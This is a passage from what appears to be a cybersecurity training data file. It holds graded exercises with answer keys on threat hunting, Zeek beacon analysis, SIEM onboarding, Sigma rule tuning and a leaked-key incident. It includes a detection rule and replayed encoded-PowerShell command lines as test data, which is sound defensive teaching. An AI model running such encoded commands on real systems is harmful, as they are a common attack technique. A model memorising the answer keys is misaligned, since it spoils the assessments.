          { id: "rep", label: "Vendor report REP-2026-120" },
          { id: "servers", label: "120 Windows servers, 2026-11-17 to 2026-12-16" },
          { id: "e4698", label: "Windows Security event 4698" },
          { id: "all", label: "Every host and every log, all time" },
        ],
        answer: { technique: "t1053", source: "rep", scope: "servers", data: "e4698" },
        explanation:
          "Lessons 2 and 3: the hypothesis page records the source, the ATT&CK technique, a scope small enough to finish and the data needed. Scheduled task creation is logged as Security event 4698, so that is where this hunt starts.",
      },
      {
        id: "gaps",
        kind: "multi",
        lesson: 3,
        prompt: "What do the scope details tell you about the data? Choose all that apply.",
        options: [
          { id: "forty", label: "Event 4698 is missing on 40 servers because the audit policy is off, so the stacked result covers 80 servers, not 120" },
          { id: "operational", label: "The Task Scheduler Operational log is disabled by default and is not collected, so task registration there cannot be searched" },
          { id: "retention", label: "SIEM retention of 30 days matches the date range, so the hunt cannot look back further in the SIEM" },
          { id: "process", label: "Process creation logs from all 120 servers can help cover part of the gap" },
          { id: "full", label: "All 120 servers were searched, because the hunt was scoped to 120" },
          { id: "empty", label: "An empty result on the 40 servers would prove they have no new tasks" },
        ],
        answer: ["forty", "operational", "retention", "process"],
        explanation:
          "Lesson 3: verify that a log source really exists before trusting a search. Event 4698 needs the Other Object Access Events audit policy, the Operational log is off unless turned on, and retention limits the look-back. An empty result can mean no data rather than no activity.",
      },
      {
        id: "queries",
        kind: "single",
        lesson: 3,
        prompt: "Before relying on the stacking query, what should you do to check that the search itself works?",
        options: [
          { id: "a", label: "Create a harmless scheduled task on a test host and confirm the query finds it" },
          { id: "b", label: "Run it once across every host and all time, and trust a result with no rows" },
          { id: "c", label: "Assume the field names in the documentation match your SIEM" },
          { id: "d", label: "Delete the task events it finds so the next run is cleaner" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a query that cannot find a known example is worthless. Field names depend on how your SIEM parses the event, so test against a known task, and never alter the evidence you are searching.",
      },
      {
        id: "leads",
        kind: "table",
        lesson: 4,
        prompt: "Give each row of the stacked result its verdict, using the owner's reply and the clues from the lessons.",
        columns: ["Task", "Verdict"],
        rows: [
          { id: "backup", label: "BackupNightly (412 runs, 38 hosts, svc-backup)", cells: [{ id: "backup", column: "Verdict" }] },
          { id: "onedrive", label: "OneDriveSyncHelper (1 host, standard user, script in a Temp folder, encoded command)", cells: [{ id: "onedrive", column: "Verdict" }] },
          { id: "cleanup", label: "Cleanup_Temp_Files (1 host, jordan.admin, D:\\Tools)", cells: [{ id: "cleanup", column: "Verdict" }] },
        ],
        options: [
          { id: "expected", label: "Expected: matches the baseline of backup tooling" },
          { id: "suspicious", label: "Unexplained and suspicious: escalate" },
          { id: "explained", label: "Explained: the owner confirmed it (record who said so)" },
          { id: "delete", label: "Delete the task now to stop it" },
        ],
        answer: { backup: "expected", onedrive: "suspicious", cleanup: "explained" },
        explanation:
          "Lesson 4: rare is not bad and a name is not proof. OneDriveSyncHelper combines a rare name, a standard user on a server, a user-writable folder and an encoded command, and nobody can explain it. Cleanup_Temp_Files is rare too, but its owner confirmed it. Do not delete a suspicious task, because that destroys evidence.",
      },
      {
        id: "tail",
        kind: "multi",
        lesson: 6,
        prompt: "You stack scheduled-task actions to find rare values. Which practices follow the lessons? Choose all that apply.",
        options: [
          { id: "hosts", label: "Count distinct hosts per value, so one noisy machine does not hide everything else" },
          { id: "tail", label: "Read the rarest values first, but treat each as a lead to check, not a verdict" },
          { id: "path", label: "Stack on the full path or signer as well as the name, because a malicious file can copy a common name" },
          { id: "compare", label: "Compare against the baseline from a period that did not already contain the attack" },
          { id: "events", label: "Count raw events and ignore the number of hosts" },
          { id: "rare", label: "Escalate every rare value as an incident" },
        ],
        answer: ["hosts", "tail", "path", "compare"],
        explanation:
          "Lessons 4 and 6: stacking shows where to look, not what you found. Counting distinct hosts, stacking on more than the name, and judging against a clean baseline keep the list short and honest. Treating every rare value as an incident wastes time and teaches the team to distrust hunts.",
      },
      {
        id: "writeup",
        kind: "order",
        lesson: 5,
        prompt: "Put the end of the hunt in order.",
        items: [
          { id: "rule", label: "Turn the precise search into a scheduled detection with an allow-list, and record the hunt ID as its origin" },
          { id: "escalate", label: "Hand the unexplained task and your notes to incident response without deleting anything" },
          { id: "record", label: "Write the hunt record: hypothesis, scope, queries, results, the 40-server gap and the conclusion" },
          { id: "verdicts", label: "Write a verdict and its source for every lead you checked" },
          { id: "gap", label: "Raise a ticket to enable the audit policy on the 40 servers that did not log event 4698" },
        ],
        answer: ["verdicts", "escalate", "record", "gap", "rule"],
        explanation:
          "Lessons 4 and 5: finish the leads with recorded verdicts, hand a real finding to the incident process with the evidence intact, write the record including coverage gaps, fix the gap, then turn the precise search into a rule with an allow-list, as module 36 teaches.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "network-security-monitoring-with-zeek-and-suricata",
    slug: "find-the-beacon-in-the-zeek-logs",
    ticket: {
      id: "REQ-4072",
      title: "Find the Beacon in the Zeek Logs",
      priority: "High",
      from: "Dana Whitfield, SOC Team Lead",
      request:
        "Suricata raised a low-severity alert about a rare TLS fingerprint on a finance laptop. Use yesterday's Zeek logs to decide whether that host is beaconing, and write up the evidence so the incident team can act.",
      requirements: [
        "Use the evidence on this page: Dana's note, the connection summary, the gap list, the baseline table and the log excerpts.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Dana's note",
        kind: "email",
        body:
          "Subject: Rare TLS fingerprint on a finance laptop\n\nHi,\nSuricata flagged 10.20.30.41 (finance laptop) for a TLS fingerprint that no other host uses. The sensor sits on the core switch SPAN port, so it sees all internal-to-internet traffic. I have pulled yesterday's Zeek logs into the case. Please tell me whether this is a beacon, what proves it, and what we should do first. Please do not block anything until we agree a plan.\nThanks, Dana",
      },
      {
        id: "summary",
        title: "conn.log summary: internal host to external destination, last 24 hours",
        kind: "table",
        body:
          "Pair | Connections | Typical gap | Bytes out / in per connection | Hours active | Notes\nA: 10.20.30.41 to 203.0.113.50:443 | 1,438 | 49 to 71 s | about 310 / 1,180 | all 24 hours | SNI files.example.net, registered 6 days ago\nB: 10.20.30.17 to 198.51.100.10:443 | 288 | 300 s, every gap within 1 s | about 1,500 / 9,000 | all 24 hours | SNI updates.example.org, on the allow list as the OS update check\nC: 10.20.30.22 to 192.0.2.80:443 | 41 | 2 s to 40 min, no pattern | 2 KB to 4 MB, varied | 08:30 to 17:45 only | Several different SNI names",
      },
      {
        id: "gaps",
        title: "Gaps in seconds between consecutive connections, pair A (first twelve)",
        kind: "log",
        body:
          "52 67 58 71 49 63 60 55 68 57 50 66",
      },
      {
        id: "excerpts",
        title: "Log excerpts for one pair A connection (JSON, trimmed)",
        kind: "log",
        body:
          "conn.log: uid=CZkVq4mXw1a ts=1765900812.4 id.orig_h=10.20.30.41 id.resp_h=203.0.113.50 id.resp_p=443 service=ssl duration=0.8 orig_bytes=312 resp_bytes=1180\ndns.log:  uid=CIq39r2Lk0b query=files.example.net answers=203.0.113.50\nssl.log:  uid=CZkVq4mXw1a server_name=files.example.net version=TLSv13 ja3=<seen on no other host>",
      },
      {
        id: "baseline",
        title: "TLS fingerprint baseline (known-clean workstation group)",
        kind: "table",
        body:
          "Fingerprint | Hosts | Program\nBrowser A | 412 | Managed Chrome\nBrowser B | 38 | Edge\nAgent C | 3 | Approved backup agent\n(no entry) | 1 | 10.20.30.41, the fingerprint in Suricata's alert",
      },
    ],
    parts: [
      {
        id: "join",
        kind: "single",
        lesson: 1,
        prompt: "Dana gives you one conn.log line for pair A. Which field lets you find the matching DNS and TLS lines for that same connection?",
        options: [
          { id: "uid", label: "uid, the unique id that appears in every Zeek log describing that connection" },
          { id: "ts", label: "ts, because only one connection can happen at a given second" },
          { id: "port", label: "id.resp_p, because 443 is unique to this connection" },
          { id: "state", label: "conn_state, because it names the destination" },
        ],
        answer: "uid",
        explanation:
          "Lesson 1: every connection gets a uid, and the same uid appears in conn.log, dns.log, ssl.log and files.log. Timestamps and ports repeat across many connections, so they cannot join the logs.",
      },
      {
        id: "gapsize",
        kind: "single",
        lesson: 3,
        prompt: "The malware is believed to beacon every 60 seconds with 20 percent jitter. Which gaps would you expect to see?",
        options: [
          { id: "exact", label: "Exactly 60 seconds every time" },
          { id: "cluster", label: "Gaps clustered around 60 seconds, roughly 48 to 72 seconds" },
          { id: "random", label: "Gaps anywhere between 1 second and 10 minutes with no pattern" },
          { id: "double", label: "Gaps of about 120 seconds, because jitter doubles the interval" },
        ],
        answer: "cluster",
        explanation:
          "Lesson 3: jitter loosens the pattern but the gaps stay clustered around the interval. Looking only for exact intervals misses a beacon with jitter, and a pattern-free spread is more like a person browsing.",
      },
      {
        id: "classify",
        kind: "table",
        lesson: 3,
        prompt: "Classify each pair in the connection summary.",
        columns: ["Pair", "Assessment"],
        rows: [
          { id: "pa", label: "Pair A: 1,438 connections, gaps 49 to 71 s, similar sizes, all 24 hours, domain 6 days old", cells: [{ id: "pa", column: "Assessment" }] },
          { id: "pb", label: "Pair B: 288 connections, gaps 300 s within 1 s, SNI on the allow list as the OS update check", cells: [{ id: "pb", column: "Assessment" }] },
          { id: "pc", label: "Pair C: 41 connections, irregular gaps, varied sizes, 08:30 to 17:45 only", cells: [{ id: "pc", column: "Assessment" }] },
        ],
        options: [
          { id: "lead", label: "Strong beacon lead: investigate" },
          { id: "known", label: "Known harmless beacon: on the allow list" },
          { id: "human", label: "Looks like a person browsing: not a beacon" },
        ],
        answer: { pa: "lead", pb: "known", pc: "human" },
        explanation:
          "Lesson 3: regular gaps with jitter, similar sizes, activity at all hours and a newly seen domain make pair A a strong lead. Pair B is regular too, but regular is not the same as malicious: update checks beacon and belong on an allow list. Pair C has no rhythm and follows office hours.",
      },
      {
        id: "fingerprint",
        kind: "single",
        lesson: 2,
        prompt: "The baseline shows the laptop's TLS fingerprint on no other host. What does that tell you?",
        options: [
          { id: "lead", label: "A lead: it identifies the client program, and a program no other host uses is worth checking on the endpoint" },
          { id: "proof", label: "Proof that the laptop is infected with one named malware family" },
          { id: "safe", label: "Nothing, because fingerprints only matter for web browsers" },
          { id: "block", label: "A reason to block every host that shares any fingerprint with it" },
        ],
        answer: "lead",
        explanation:
          "Lesson 2: a fingerprint identifies a client implementation, not a person or a piece of malware, and many programs share a library. Use it for hunting and triage, and treat a match or mismatch as a lead, not proof.",
      },
      {
        id: "signals",
        kind: "multi",
        lesson: 4,
        prompt: "The traffic is encrypted. Which facts can you use without decrypting anything?",
        options: [
          { id: "age", label: "The server name is a domain registered 6 days ago" },
          { id: "shape", label: "Short, regular, similar-sized exchanges at all hours" },
          { id: "fp", label: "The TLS fingerprint is seen on no other host" },
          { id: "payload", label: "The commands the attacker sent inside the TLS session" },
          { id: "safe", label: "The connection uses TLS 1.3, so it must be safe" },
        ],
        answer: ["age", "shape", "fp"],
        explanation:
          "Lesson 4: metadata, the server name, the shape of the traffic and the fingerprint are visible. The payload is not, and encryption proves nothing either way: malware uses TLS too.",
      },
      {
        id: "pivot",
        kind: "order",
        lesson: 5,
        prompt: "Put the investigation in order, from the Suricata alert to the case note.",
        items: [
          { id: "note", label: "Write the case note with each query, the result and what you could not see" },
          { id: "dns", label: "Use the uid to read dns.log and see which name the host asked for" },
          { id: "endpoint", label: "Ask the endpoint team which process on the laptop opened the connection" },
          { id: "conn", label: "Pull the pair's connections from conn.log and work out the count and the gaps" },
          { id: "ssl", label: "Read ssl.log for the server name and the fingerprint" },
        ],
        answer: ["conn", "dns", "ssl", "endpoint", "note"],
        explanation:
          "Lesson 5: pivot from the alert to the conn record for size and timing, then dns for the name, tls for the server and fingerprint, and the endpoint for the process. Record the path in the case notes so a colleague can repeat it.",
      },
      {
        id: "action",
        kind: "single",
        lesson: 3,
        prompt: "Dana asked for the first action. What do you recommend?",
        options: [
          { id: "escalate", label: "Escalate with the evidence, collect more (endpoint process, longer window) and agree the containment plan before blocking" },
          { id: "block", label: "Block 203.0.113.50 at the firewall now" },
          { id: "close", label: "Close the alert, because the traffic is encrypted and no content was seen" },
          { id: "allow", label: "Add the destination to the allow list so the alert stops" },
        ],
        answer: "escalate",
        explanation:
          "Lesson 3: blocking straight away alerts the attacker and can lose the chance to collect evidence. Escalate, keep investigating and block when the team agrees the plan.",
      },
      {
        id: "writeup",
        kind: "multi",
        lesson: 5,
        prompt: "Which items belong in the evidence section of your case note?",
        options: [
          { id: "pair", label: "Both addresses, the uid, the times and the number of connections" },
          { id: "rhythm", label: "The typical interval and jitter, and the bytes in each direction" },
          { id: "source", label: "Which log each fact came from, and what you could not see (payload and file contents)" },
          { id: "family", label: "The name of the malware family, stated as fact" },
          { id: "decrypted", label: "The decrypted contents of the traffic" },
        ],
        answer: ["pair", "rhythm", "source"],
        explanation:
          "Lessons 1 and 5: write the uid, times, hosts and bytes, and which log each fact came from, then say clearly what you could not see. A line of metadata is not a verdict, and you cannot quote content you never decrypted.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "siem-fundamentals",
    slug: "onboard-a-log-source-to-the-siem",
    ticket: {
      id: "REQ-4031",
      title: "Onboard a Log Source to the SIEM",
      priority: "Normal",
      from: "Ben Alvarez, Security Team Lead",
      request:
        "The new HR system must send logs to the SIEM. Plan the onboarding and prove the logs are usable before we call it done.",
      requirements: [
        "Use the evidence on this page: Ben's note, the HR system profile, the raw samples and the first test results.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Ben's note",
        kind: "email",
        body:
          "Subject: HR system logs\n\nHi,\nHR Systems have asked us to connect the new HR application to the SIEM. They hope it will stop anyone exporting employee records they should not. I want a plan I can sign off: what to collect, how, and how we prove it works. Use the checklist from the team wiki.\nBen",
      },
      {
        id: "profile",
        title: "HR system profile",
        kind: "table",
        body:
          "Item | Detail\nHost | hr-app01 (Linux), 192.0.2.60\nOwner | HR Systems team\nAudit log | /var/log/hr-app/audit.log, one line per event\nEvents it writes | logon success and failure, role changes, record exports, admin configuration changes, verbose debug output\nVolume | about 2 GB a day including debug output; about 150 MB without it\nSensitive data | Export lines include the filter used, and some filters contain a salary range\nClock | Server set to US Central time; the log lines carry no time zone",
      },
      {
        id: "raw",
        title: "Raw audit lines (sample)",
        kind: "log",
        body:
          "2026-12-16 09:14:02 LOGON result=denied user=jsmith client_ip=198.51.100.23\n2026-12-16 09:14:09 LOGON result=denied user=jsmith client_ip=198.51.100.23\n2026-12-16 09:15:40 LOGON result=ok user=jsmith client_ip=198.51.100.23\n2026-12-16 09:21:11 EXPORT action=export user=jsmith filter=\"salary>90000\" rows=412",
      },
      {
        id: "test",
        title: "First test in the SIEM (the learner searched under the normalised names)",
        kind: "table",
        body:
          "Test event | @timestamp shown | user.name | source.ip | event.outcome | Notes\n3 failed logons, 1 success | 15:14:02Z to 15:15:40Z | empty on the failed logons | 198.51.100.23 | failure, failure, success | Events were generated at 09:14 server time\n1 export | 15:21:11Z | jsmith | 198.51.100.23 | (none) | filter text containing the salary range is searchable",
      },
    ],
    parts: [
      {
        id: "limits",
        kind: "single",
        lesson: 1,
        prompt: "HR Systems hope the SIEM will stop staff exporting records they should not. What is the accurate answer?",
        options: [
          { id: "detect", label: "No. The SIEM detects and supports investigation; preventing it is the job of access control on the application" },
          { id: "stop", label: "Yes. A SIEM blocks suspicious actions as they happen" },
          { id: "auto", label: "Yes, as long as the SIEM is also a SOAR" },
          { id: "all", label: "No. A SIEM cannot search HR logs at all" },
        ],
        answer: "detect",
        explanation:
          "Lesson 1: a SIEM does not prevent attacks. It collects, searches, correlates and alerts, so people can detect and investigate. Prevention belongs to access control, patching and similar controls, and the SIEM only knows what it is sent.",
      },
      {
        id: "events",
        kind: "multi",
        lesson: 5,
        prompt: "Which events should the HR application send to the SIEM?",
        options: [
          { id: "auth", label: "Logon success and failure" },
          { id: "roles", label: "Role changes and admin configuration changes" },
          { id: "export", label: "Record export actions" },
          { id: "debug", label: "Verbose debug output, in case it is useful" },
          { id: "everything", label: "Every field of every employee record" },
        ],
        answer: ["auth", "roles", "export"],
        explanation:
          "Lesson 5: authentication, administrative changes and access to sensitive data are the priority. Verbose debug output only costs money and buries useful events, and sending whole records spreads personal data.",
      },
      {
        id: "method",
        kind: "single",
        lesson: 2,
        prompt: "How should hr-app01's audit log reach the collector?",
        options: [
          { id: "agent", label: "An agent on hr-app01 reading the audit log and sending over TLS, buffering if the network drops" },
          { id: "udp", label: "UDP syslog to the collector, because it is simplest" },
          { id: "csv", label: "A person emails a CSV of the log each week" },
          { id: "share", label: "Open a file share to the log directory for the whole company" },
        ],
        answer: "agent",
        explanation:
          "Lessons 2 and 5: an agent suits a server, buffers events if the network drops and can use an encrypted, acknowledged transport. UDP syslog can lose messages silently, and a weekly CSV is far too slow to detect anything.",
      },
      {
        id: "time",
        kind: "single",
        lesson: 2,
        prompt: "The test events were created at 09:14 server time but the SIEM shows 15:14Z. What is the fix?",
        options: [
          { id: "zone", label: "Tell the parser the source's time zone, or log in UTC, and confirm the clock is NTP-synchronised" },
          { id: "ignore", label: "Leave it: analysts can add six hours in their heads" },
          { id: "delete", label: "Delete the timestamp field and use the arrival time" },
          { id: "local", label: "Change the SIEM to show local time for every source" },
        ],
        answer: "zone",
        explanation:
          "Lesson 2: events must carry the correct time and time zone, and clocks must be synchronised, or events from different systems will not line up. Store and compare in UTC. Fix it at the source or in the parser, not by guessing.",
      },
      {
        id: "fields",
        kind: "table",
        lesson: 2,
        prompt: "Map the raw audit fields to the normalised field names the SIEM uses (ECS style).",
        columns: ["Raw field", "Normalised field"],
        rows: [
          { id: "user", label: "user=jsmith", cells: [{ id: "user", column: "Normalised field" }] },
          { id: "ip", label: "client_ip=198.51.100.23", cells: [{ id: "ip", column: "Normalised field" }] },
          { id: "result", label: "result=denied", cells: [{ id: "result", column: "Normalised field" }] },
          { id: "act", label: "action=export", cells: [{ id: "act", column: "Normalised field" }] },
        ],
        options: [
          { id: "user.name", label: "user.name" },
          { id: "source.ip", label: "source.ip" },
          { id: "event.outcome", label: "event.outcome" },
          { id: "event.action", label: "event.action" },
          { id: "host.name", label: "host.name" },
        ],
        answer: { user: "user.name", ip: "source.ip", result: "event.outcome", act: "event.action" },
        explanation:
          "Lessons 2 and 6: a schema gives every source the same names, so a detection written for one source keeps working for another. The client address is the source, not the host, and the outcome and action go in the event fields. Keep the raw event too.",
      },
      {
        id: "fix",
        kind: "multi",
        lesson: 5,
        prompt: "Which findings from the first test must be fixed before go-live?",
        options: [
          { id: "empty", label: "user.name is empty on the failed logons, so the parsing does not cover those lines" },
          { id: "salary", label: "The salary range in the export filter is searchable by anyone with access to the index" },
          { id: "zone", label: "The timestamps are six hours out" },
          { id: "raw", label: "The raw event is kept next to the parsed fields" },
          { id: "found", label: "The test events were found at all" },
        ],
        answer: ["empty", "salary", "zone"],
        explanation:
          "Lesson 5: confirm parsing and time, and check data sensitivity: mask or remove sensitive values and restrict who can search the index. Keeping the raw event is good practice, and finding the test events is the point of testing.",
      },
      {
        id: "steps",
        kind: "order",
        lesson: 5,
        prompt: "Put the onboarding steps in order.",
        items: [
          { id: "health", label: "Add a health alert for a silent source and name an owner" },
          { id: "purpose", label: "Agree the purpose: which questions and detections the logs must support" },
          { id: "test", label: "Generate known events and find them with the right fields and times" },
          { id: "method", label: "Choose the events and the collection method" },
          { id: "volume", label: "Estimate volume and set retention" },
          { id: "sensitive", label: "Check for sensitive data, mask it and restrict access" },
        ],
        answer: ["purpose", "method", "sensitive", "volume", "test", "health"],
        explanation:
          "Lesson 5: start with the purpose, then choose events and method, deal with sensitive data, plan volume and retention, test with known events, and finish with health monitoring and an owner so a silent feed is noticed.",
      },
      {
        id: "panels",
        kind: "table",
        lesson: 4,
        prompt: "Pick the best panel for each question on the first HR dashboard.",
        columns: ["Question", "Panel"],
        rows: [
          { id: "trend", label: "How did failed logons change across the day?", cells: [{ id: "trend", column: "Panel" }] },
          { id: "top", label: "Which accounts have the most failed logons?", cells: [{ id: "top", column: "Panel" }] },
          { id: "quiet", label: "Has the HR feed stopped sending events?", cells: [{ id: "quiet", column: "Panel" }] },
        ],
        options: [
          { id: "timechart", label: "A time chart" },
          { id: "toptable", label: "A top-accounts table or bar chart" },
          { id: "health", label: "A data-health table of last event time per source" },
        ],
        answer: { trend: "timechart", top: "toptable", quiet: "health" },
        explanation:
          "Lesson 4: a time chart shows change over time, a table or bar chart shows the top sources and users, and a data-health panel reveals a source that has gone quiet, which is itself a finding.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "detection-engineering-as-code",
    slug: "convert-a-sigma-rule-and-prove-it-fires",
    ticket: {
      id: "REQ-4079",
      title: "Convert a Sigma Rule and Prove It Fires",
      priority: "Normal",
      from: "Marcus Bell, Detection Engineering Lead",
      request:
        "A colleague drafted a Sigma rule for suspicious encoded PowerShell. Fix it, convert it for our SIEM, prove it fires on replayed events and in a lab, and tell me whether it is good enough for production.",
      requirements: [
        "Use the evidence on this page: Marcus's note, the draft rule, the SIEM field list, the replay results and last month's alert numbers.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Encoded PowerShell rule\n\nHi,\nThe draft is in a branch. When I ran the replay, it alerted on an odd file in a user's Downloads folder and then returned nothing at all in the lab SIEM. Please sort out the logic, the conversion and the tests. We keep rules in Git, so I expect a pull request, not a console edit.\nMarcus",
      },
      {
        id: "rule",
        title: "Draft rule (Sigma, trimmed)",
        kind: "log",
        body:
          "title: PowerShell Started With Encoded Command\nstatus: experimental\nlogsource:\n  category: process_creation\n  product: windows\ndetection:\n  selection_image:\n    Image|contains: 'powershell'\n  selection_flag:\n    CommandLine|contains|windash:\n      - ' -enc '\n      - ' -EncodedCommand '\n  condition: selection_image and selection_flag\nlevel: medium\ntags:\n  - attack.execution\n  - attack.t1059.001\n\nCommand used:\n  sigma convert -t splunk rules/powershell_encoded_command.yml",
      },
      {
        id: "fields",
        title: "Our SIEM's field list (process events)",
        kind: "table",
        body:
          "SIEM field | Meaning\nprocess.executable | Full path of the program that started\nprocess.command_line | The full command line\nprocess.parent.executable | Full path of the parent program\nuser.name | Account that ran the process",
      },
      {
        id: "replay",
        title: "Replay results (rule as drafted, field names fixed by hand)",
        kind: "table",
        body:
          "Event | Rule fired?\nR1: C:\\Users\\amy\\Downloads\\powershell-notes.exe with ' -enc ' in a note title | Yes\nR2: powershell.exe -enc SQBFAFgA, run by a lab atomic test | Yes\nR3: powershell.exe -EncodedCommand ..., run by the approved deployment tool ManageAgent | Yes\nR4: powershell.exe -File C:\\Scripts\\backup.ps1 | No\nR5: pwsh.exe /enc SQBFAFgA, run by a lab atomic test | Yes",
      },
      {
        id: "month",
        title: "Last month's alert numbers for this rule",
        kind: "table",
        body:
          "Alerts | True positives | Last tested\n25 | 5 | 2026-11-02",
      },
    ],
    parts: [
      {
        id: "logic",
        kind: "single",
        lesson: 2,
        prompt: "The rule alerted on powershell-notes.exe in a Downloads folder. What is the right change to the image selection?",
        options: [
          { id: "endswith", label: "Match Image|endswith with '\\powershell.exe' and '\\pwsh.exe'" },
          { id: "contains", label: "Keep Image|contains but add more words such as 'shell'" },
          { id: "drop", label: "Remove the image selection and rely on the command line alone" },
          { id: "level", label: "Raise the level to high so analysts look at it more carefully" },
        ],
        answer: "endswith",
        explanation:
          "Lesson 2: writing contains where endswith is meant makes the rule match far too much. A list of values under one field means or, so both program names fit in one selection, and the command-line condition still has to match too.",
      },
      {
        id: "pipeline",
        kind: "single",
        lesson: 2,
        prompt: "The converted query returned nothing in the lab SIEM. Marcus's command had no -p option. What is the most likely cause?",
        options: [
          { id: "pipeline", label: "No pipeline, so Image and CommandLine were not mapped to the field names that exist in the SIEM" },
          { id: "yaml", label: "The YAML is invalid, because sigma convert accepts only valid rules and would have failed" },
          { id: "tags", label: "The ATT&CK tags are wrong" },
          { id: "status", label: "The rule is marked experimental, so the SIEM ignores it" },
        ],
        answer: "pipeline",
        explanation:
          "Lesson 2: a backend converts Sigma to a platform's query and a pipeline maps Sigma field names to that platform's names. Forgetting the pipeline leaves field names that do not exist. Always read the converted query before you trust it.",
      },
      {
        id: "mapping",
        kind: "table",
        lesson: 2,
        prompt: "Map the Sigma fields to our SIEM's field names for the pipeline.",
        columns: ["Sigma field", "SIEM field"],
        rows: [
          { id: "image", label: "Image", cells: [{ id: "image", column: "SIEM field" }] },
          { id: "cmd", label: "CommandLine", cells: [{ id: "cmd", column: "SIEM field" }] },
          { id: "parent", label: "ParentImage", cells: [{ id: "parent", column: "SIEM field" }] },
          { id: "user", label: "User", cells: [{ id: "user", column: "SIEM field" }] },
        ],
        options: [
          { id: "process.executable", label: "process.executable" },
          { id: "process.command_line", label: "process.command_line" },
          { id: "process.parent.executable", label: "process.parent.executable" },
          { id: "user.name", label: "user.name" },
        ],
        answer: { image: "process.executable", cmd: "process.command_line", parent: "process.parent.executable", user: "user.name" },
        explanation:
          "Lesson 2: the pipeline renames each Sigma field to the platform's field. Map by meaning, from the SIEM's field list, and then check the converted query uses them.",
      },
      {
        id: "pr",
        kind: "order",
        lesson: 3,
        prompt: "Put the path of the fixed rule from branch to production in order.",
        items: [
          { id: "deploy", label: "After merge, the pipeline converts the rule and deploys it in an experimental, alert-only mode" },
          { id: "review", label: "A second engineer reviews the logic, the false-positive notes and the tests" },
          { id: "branch", label: "Fix the rule and add its tests in a branch" },
          { id: "ci", label: "CI checks the YAML, metadata and conversion, and runs the test cases" },
          { id: "pull", label: "Open a pull request saying what is detected, the log source, expected false positives and how it was tested" },
        ],
        answer: ["branch", "pull", "ci", "review", "deploy"],
        explanation:
          "Lesson 3: rules live in Git and change through a pull request that is checked by CI and reviewed by another engineer before merge. The pipeline then deploys, and a new rule starts in an experimental or alert-only mode.",
      },
      {
        id: "results",
        kind: "table",
        lesson: 4,
        prompt: "Read each replay result against what should have happened, and classify it.",
        columns: ["Replay event", "Result"],
        rows: [
          { id: "r1", label: "R2: encoded command from a lab atomic test; rule fired", cells: [{ id: "r1", column: "Result" }] },
          { id: "r2", label: "R3: encoded command from the approved deployment tool; rule fired", cells: [{ id: "r2", column: "Result" }] },
          { id: "r3", label: "R4: a normal -File script; rule quiet", cells: [{ id: "r3", column: "Result" }] },
          { id: "r4", label: "R5: pwsh.exe /enc from a lab atomic test; rule quiet after the image fix", cells: [{ id: "r4", column: "Result" }] },
        ],
        options: [
          { id: "tp", label: "True positive: it should alert and did" },
          { id: "fp", label: "False positive: it alerted on harmless activity; record and tune" },
          { id: "tn", label: "Correctly quiet: the negative test passed" },
          { id: "miss", label: "Missed detection: fix the rule" },
        ],
        answer: { r1: "tp", r2: "fp", r3: "tn", r4: "miss" },
        explanation:
          "Lesson 4: a good rule has positive tests that must alert and negative tests that must not. The deployment tool matches the behaviour but is harmless, so record it as a false positive and decide on an exclusion. A real technique that stays quiet is a gap, and the windash modifier is what matches the slash style of switch.",
      },
      {
        id: "lab",
        kind: "multi",
        lesson: 4,
        prompt: "Which are correct for running the atomic test T1059.001 for this rule?",
        options: [
          { id: "vm", label: "Run it on an isolated lab VM you own, after taking a snapshot" },
          { id: "cleanup", label: "Run the cleanup command afterwards" },
          { id: "chain", label: "If the rule does not fire, check in order: did the action log, did the log reach the SIEM, did the rule fire" },
          { id: "prod", label: "Run it on the production file server in business hours, because that is where the real logs are" },
          { id: "skipneg", label: "Skip the negative tests, because only the positive side matters" },
        ],
        answer: ["vm", "cleanup", "chain"],
        explanation:
          "Lesson 4: run atomic tests only on systems you own and have authorised, snapshot first, always clean up, and trace a failure through log, collection and rule in that order because each has a different fix. Test the negative side too.",
      },
      {
        id: "precision",
        kind: "single",
        lesson: 5,
        prompt: "Using last month's numbers, what is this rule's precision?",
        options: [
          { id: "p20", label: "20 percent (5 true positives out of 25 alerts)" },
          { id: "p5", label: "5 percent" },
          { id: "p80", label: "80 percent" },
          { id: "p500", label: "500 percent" },
        ],
        answer: "p20",
        explanation:
          "Lesson 5: precision is true positives divided by all alerts, so 5 divided by 25 is 20 percent. Low precision means analysts waste time and learn to ignore the rule.",
      },
      {
        id: "verdict",
        kind: "single",
        lesson: 5,
        prompt: "What should Marcus do about the 20 percent precision?",
        options: [
          { id: "tune", label: "Open a tuning ticket: exclude the known deployment tool or lower the severity, retest, and measure again next month" },
          { id: "off", label: "Switch the rule off, because a low-precision rule cannot be useful" },
          { id: "quiet", label: "Say nothing, because 5 real detections is a good result" },
          { id: "count", label: "Write ten more rules for the same technique to improve coverage" },
        ],
        answer: "tune",
        explanation:
          "Lesson 5: act on the number. A low-precision rule gets a tuning ticket, an exclusion for a known tool or a changed severity, and is measured again. Counting rules rewards many weak ones, and a technique is not covered just because a rule exists.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "cloud-incident-response-and-forensics",
    slug: "respond-to-a-leaked-cloud-access-key",
    ticket: {
      id: "INC-4068",
      title: "Respond to a Leaked Cloud Access Key",
      priority: "High",
      from: "Dana Okafor, Head of Engineering",
      request:
        "A build key was committed to a public repository. Our alerting says it was used to list storage and create a user. Work out what happened, contain it without losing evidence, and tell us what to set up so the next one is faster.",
      requirements: [
        "Use the evidence on this page: Dana's note, the CloudTrail excerpt, the key owner's normal behaviour and the evidence plan.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Dana's note",
        kind: "email",
        body:
          "Subject: Build key in a public repo\n\nHi,\nA developer pushed a config file with the build-bot access key to a public repository this morning. We took the file down within the hour, but the alert says the key was used from an address we do not recognise. I need to know what the attacker did, whether they can still get in, and how we keep this evidence usable if it goes to our insurer. This is our own account and you are authorised to investigate it.\nDana",
      },
      {
